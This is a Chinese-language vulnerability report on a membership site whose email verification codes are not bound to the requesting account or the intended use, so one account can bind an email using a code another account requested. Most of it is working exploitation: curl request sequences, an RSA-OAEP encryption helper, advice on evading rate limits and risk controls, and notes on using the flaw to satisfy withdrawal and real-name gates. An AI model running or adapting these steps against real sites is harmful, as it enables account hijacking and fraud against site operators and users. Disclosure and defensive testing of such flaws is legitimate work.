# 会员站邮箱验证码绑定语义缺陷：A 账号申请的码可被 B 账号用于绑定同一邮箱

## 0. 一句话
`/site/api/v1/user/sendCode/one` 下发的 6 位邮箱验证码只与「目标邮箱 + cate/type 枚举」关联，
**不与申请它的会员账号绑定，也不与最终消费它的接口（场景）强绑定**；
因此同租户任意会员账号（甚至用其它场景申请的码）都能调 `/site/api/v1/user/member/bindEmail`
把该邮箱绑到自己账号上，且服务端真实落库（`bindEmail=true`）。

## 1. 前置条件
| 项 | 说明 |
|---|---|
| 两个自建会员账号 | 图片码注册 `/site/api/v1/user/register/defaultKaptcha` → `/site/api/v1/user/register`；或 `loginRegisterByTg` 免凭据创建 |
| 一个可读取的临时邮箱 | 本例 mail.tm REST API，邮箱地址无需预先验证归属 |
| 站点 RSA 公钥 | 前端 bundle 硬编码（与注册/登录 xs_sn 同一把）；`xs_s0 = base64(RSA-OAEP-SHA256(email))`，MGF1 同为 SHA-256 |
| 公共请求头 | `X-API-CLIENT: web`、`X-API-VERSION: 1.0.0`、`X-API-XXX: <前端 bundle 硬编码静态值>`、`X-API-SITE: <siteId>`；会员态再加 `X-API-TOKEN` |
| 频控 | 串行请求，间隔 ≥3s，带真实浏览器 UA |

> 明文路径被服务端接受时可直接 POST `/site/api/v1/user/...`；若 404 或返回 SPA 外壳，
> 说明该租户强制私密信道：`POST /xxxx/<b64(AES-256-CBC(ts_sec + path))>`，`body = b64(AES(json))`。

## 2. 最小复现序列
### 2.1 基线（账号 D 尚未绑邮箱）
```bash
curl -sS -X POST 'https://<HOST>/site/api/v1/user/member/info' \
  -H 'Content-Type: application/json' -H 'X-API-CLIENT: web' \
  -H 'X-API-SITE: <siteId>' -H 'X-API-XXX: <静态值>' \
  -H 'X-API-TOKEN: <D_TOKEN>' -d '{}'
# 期望含 "bindEmail": false
```

### 2.2 账号 C 为目标邮箱申请验证码
```bash
curl -sS -X POST 'https://<HOST>/site/api/v1/user/sendCode/one' \
  -H 'Content-Type: application/json' -H 'X-API-CLIENT: web' \
  -H 'X-API-SITE: <siteId>' -H 'X-API-XXX: <静态值>' \
  -H 'X-API-TOKEN: <C_TOKEN>' \
  -d '{"cate":"1","type":"1","sendCodeNum":"gx****@<临时邮箱域名>","xs_s0":"<RSA-OAEP-SHA256(目标邮箱明文)>"}'
# → 200 {"status_code":6000,"message":"获取验证码成功"}
# 目标邮箱收到：「收到验证码：528716，5分钟内有效」
```

### 2.3 账号 D 用 C 申请到的码绑定同一邮箱（关键一步）
```bash
curl -sS -X POST 'https://<HOST>/site/api/v1/user/member/bindEmail' \
  -H 'Content-Type: application/json' -H 'X-API-CLIENT: web' \
  -H 'X-API-SITE: <siteId>' -H 'X-API-XXX: <静态值>' \
  -H 'X-API-TOKEN: <D_TOKEN>' \
  -d '{"email":"gx****@<临时邮箱域名>","code":"528716"}'
# → 200 {"data":"","message":"操作成功","status_code":6000}
```

### 2.4 回读确认真实落库
```bash
# 再次 POST /site/api/v1/user/member/info  {}
# → {"email":"gx****@<临时邮箱域名>","bindEmail":true}
```

### 2.5 跨场景验证（码与用途也未强绑定）
```bash
# C 用非绑定场景 cate=1,type=2 为另一邮箱申请
curl -sS -X POST 'https://<HOST>/site/api/v1/user/sendCode/one' ... \
  -d '{"cate":"1","type":"2","sendCodeNum":"gv9****@<临时邮箱域名>","xs_s0":"<RSA-OAEP-SHA256(另一邮箱)>"}'
# → 6000，收到 906254
# D 仍用 cate1/type1 的 bindEmail 提交该码
# → 200 {"message":"操作成功","status_code":6000}
```

## 3. 阴性对照（证明边界，避免误判）
| 变体 | 结果 | 说明 |
|---|---|---|
| 错误码 `111111` | 6008「验证码有误」 | 且**不消耗**真码，真码随后仍可用 |
| 成功用过的码再提交 | 6008「验证码有误」 | 码一次性 |
| 换另一个邮箱提交同一码 | 6008「验证码有误」 | 码与目标邮箱绑定 |
| 发给 M2 的码去绑 M3 | 6008「验证码有误」 | 同上 |
| 跨账号使用真码 | **6000 操作成功** | 缺陷点 |

## 4. 判据总结
认定成立需同时满足：
1. 发码接口 6000 且目标邮箱实际收件；
2. **非申请账号**用该码 bindEmail 返回 6000；
3. member/info 回读 `bindEmail=true` 且 `email` 为目标邮箱（真实持久化，非前端假成功）；
4. （可选，加强）`cate/type` 错位申请的码仍被 bindEmail 接受。

## 5. 常见失败原因
- **6008「验证码有误」**：超过 5 分钟、码已被使用、邮箱与发码时不一致、`xs_s0` 密文口径错（MGF1-SHA1 vs SHA-256 / 公钥不是当前那把 / 用了 PKCS#1 v1.5）；
- **6001「请重新登录」**：`X-API-TOKEN` 缺失或失效；
- **404 / SPA 外壳**：该租户强制 `/xxxx/` AES 信封，需从 bundle 取 key/iv 后按 `path=b64(AES(ts+path))`、`body=b64(AES(json))` 重发；
- **返回 6000 但 member/info 未变**：疑似幂等或前端假成功，必须回读；
- **403 / TLS EOF / 连接重置**：风控，放慢到 ≥3s、补齐浏览器 UA/Origin/Referer，或走平台出口。

## 6. 影响与延伸
- 邮箱绑定这道「归属证明」失效：任意同租户账号可把任意可控/受害者邮箱挂到自己账号上，
  是提现前置门（实名 + 邮箱/手机）的关键一步，也与「账号找回/换绑」链路相关。
- 检测同类系统时的通用手法：**A 账号发码 → B 账号消费**；再用**错位 cate/type** 复测一次，
  两条都成立即证明验证码未做账号/场景绑定。
- 同接口族还有手机验证码、`member/bindOther` 实名绑定；若同样只校验密文/码值不校验归属，
  可用同一思路补齐全部前置门（参见同族 bindOther 条目）。

## 7. 复现辅助（RSA-OAEP 加密邮箱）
```python
import base64
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

def rsa_oaep_b64(text: str, pub_pem_path: str) -> str:
    with open(pub_pem_path, "rb") as f:
        pub = serialization.load_pem_public_key(f.read())
    ct = pub.encrypt(
        text.encode(),
        padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                     algorithm=hashes.SHA256(), label=None),
    )
    return base64.b64encode(ct).decode()
```
> 口径不确定时，优先在目标页面上下文用 `crypto.subtle.importKey('spki', ...)` +
> `RSA-OAEP{hash:'SHA-256'}` 加密后 `btoa`，从浏览器直接取最稳。
